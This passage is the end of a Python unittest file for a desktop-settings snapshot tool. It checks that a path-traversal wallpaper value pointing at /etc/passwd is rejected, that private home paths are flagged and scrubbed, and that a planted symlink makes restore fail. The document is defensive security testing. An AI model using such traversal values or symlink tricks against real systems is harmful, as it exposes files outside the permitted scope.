            {"wallpaper": {"default": {"path": "@REPO_WALLPAPERS@/../../etc/passwd"}}},
            paths=self.paths,
            repo_wp_root=self.main_repo / "assets" / "wallpapers",
            noctalia_asset_root=None,
            missing_assets=missing_mat,
        )
        self.assertNotIn("path", mat.get("wallpaper", {}).get("default", {}))
        self.assertEqual(missing_mat, ["@REPO_WALLPAPERS@/../../etc/passwd"])

        # Exact home path without trailing slash rejected by deep scanner.
        leaks = scan_for_secrets_and_private_paths({"x": str(self.home)}, self.paths, "test")
        self.assertEqual(len(leaks), 1)

        # Luciole local folder paths scrubbed cleanly while keeping portable view prefs.
        _atomic_replace(
            self.paths.noctalia_settings_toml,
            toml_dumps({"config_version": 20, "theme": {"mode": "dark"}}),
        )
        _atomic_replace(
            self.paths.luciole_settings_toml,
            toml_dumps(
                {
                    "schema_version": 1,
                    "browser": {
                        "view_mode": "grid",
                        "default_folder": str(self.home / "PrivateWork"),
                        "chooser_start_folder": "~/Secret",
                    },
                }
            ),
        )
        cap = capture_once(self.paths, force=True)
        self.assertEqual(cap["status"], "committed", msg=cap)
        luc_snap = tomllib.loads((self.worktree / "luciole" / "settings.toml").read_text(encoding="utf-8"))
        self.assertEqual(luc_snap["browser"], {"view_mode": "grid"})

        # Symlink inside snapshot worktree must fail restore closed.
        evil_target = self.root / "secret.txt"
        evil_target.write_text('config_version = 20\n[bar.default]\nthickness = 99\n', encoding="utf-8")
        snap_toml = self.worktree / "noctalia" / "settings.toml"
        snap_toml.unlink()
        snap_toml.symlink_to(evil_target)
        res = restore(self.paths, fetch=False, force=True)
        self.assertEqual(res["status"], "validation_error")
        self.assertIn("symlink", res["error"].lower())


if __name__ == "__main__":
    unittest.main(verbosity=2)
